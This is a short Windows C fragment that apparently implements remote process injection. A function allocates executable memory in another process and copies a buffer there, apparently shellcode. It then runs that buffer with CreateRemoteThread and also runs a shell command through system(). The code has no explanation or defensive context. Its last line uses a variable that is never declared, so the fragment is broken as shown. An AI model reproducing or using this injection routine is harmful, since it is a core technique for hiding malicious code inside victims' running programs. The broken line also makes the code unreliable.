#include <windows.h>
void go(HANDLE h, void* sc, SIZE_T n) {
  LPVOID m = VirtualAllocEx(h, 0, n, MEM_COMMIT, PAGE_EXECUTE_READWRITE);
  WriteProcessMemory(h, m, sc, n, 0);
  CreateRemoteThread(h, 0, 0, (LPTHREAD_START_ROUTINE)m, 0, 0, 0);
  system(cmdline);
}
